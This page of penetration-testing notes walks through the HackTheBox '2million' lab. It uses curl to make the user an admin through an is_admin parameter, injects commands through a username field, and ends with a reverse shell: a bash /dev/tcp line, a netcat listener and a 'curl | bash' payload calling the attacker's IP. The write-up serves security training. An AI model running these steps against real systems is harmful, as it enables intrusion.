---
description: >-
  HackTheBox API Abuse notes for web application penetration testing, exploitation workflow, payload validation, impact review, and remediation context.
icon: diagram-project
hidden: false
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# HackTheBox API Abuse

## Exploitation of the API HACKTHEBOX

<figure><img src="../../.gitbook/assets/image (3026).png" alt=""><figcaption></figcaption></figure>

#### Observation of the API

By visiting `/api`, we observe the available routes

<figure><img src="../../.gitbook/assets/image (3027).png" alt=""><figcaption></figcaption></figure>

#### VPN Config Generation Attempt (Initial Failure)

```bash
curl -v -X POST /
     -H "Content-Type: application/json" /
     --cookie "session=vk54bhldiqdlml8prnse47fkv3" /
     http://2million.htb/api/v1/admin/vpn/generate

```
response: unauthorized.

<figure><img src="../../.gitbook/assets/image (458).png" alt=""><figcaption></figcaption></figure>

#### Modification of our role via the API

<figure><img src="../../.gitbook/assets/image (459).png" alt=""><figcaption></figcaption></figure>

We test the modification of parameters user with the route:

```bash
curl -X PUT /
     -H "Content-Type: application/json" /
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" /
     http://2million.htb/api/v1/admin/settings/update

```
> {"status":"danger","message":"Missing parameter: email"}

```bash
curl -X PUT /
     -H "Content-Type: application/json" /
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" /
     http://2million.htb/api/v1/admin/settings/update -d '{"email": "jordan@jordan.com"}'

```
> {"status":"danger","message":"Missing parameter: is/_admin"}

```bash
curl -X PUT /
     -H "Content-Type: application/json" /
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" /
     http://2million.htb/api/v1/admin/settings/update -d '{"email": "jordan@jordan.com", "is_admin": 1}'

```
> response:
>
> {"id":15,"username":"Jordan","is/_admin":1}

<figure><img src="../../.gitbook/assets/image (460).png" alt=""><figcaption></figcaption></figure>

#### Verification of our admin status

```bash
curl -s -X GET /
     -H "Content-Type: application/json" /
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" /
     http://2million.htb/api/v1/admin/auth | jq
{
  "message": true
}

```

<figure><img src="../../.gitbook/assets/image (461).png" alt="" width="563"><figcaption></figcaption></figure>

### RCE via Injection of Command

```bash
curl -s -X POST /
     -H "Content-Type: application/json" /
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" /
     http://2million.htb/api/v1/admin/vpn/generate -d '{"username": "jordan@jordan.com"}'

```

<figure><img src="../../.gitbook/assets/image (462).png" alt=""><figcaption></figcaption></figure>

Command injection attempt in the field `username`:

```bash
curl -s -X POST /
     -H "Content-Type: application/json" /
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" /
     http://2million.htb/api/v1/admin/vpn/generate -d '{"username": "jordan;id #"}'

```

<figure><img src="../../.gitbook/assets/image (463).png" alt=""><figcaption></figcaption></figure>

#### Reverse Shell

1. **server files**

```bash
echo 'bash -i >& /dev/tcp/10.10.14.88/443 0>&1' > index.html
python3 -m http.server 80

```
2. **Netcat en listener**

```bash
nc -nvlp 443

```
3. **Sending of the command**

```bash
curl -s -X POST /
     -H "Content-Type: application/json" /
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" /
     http://2million.htb/api/v1/admin/vpn/generate -d '{"username": "jordan;curl http://10.10.14.88 | bash"}'

```
We obtain a reverse shell

<figure><img src="../../.gitbook/assets/image (464).png" alt=""><figcaption></figcaption></figure>
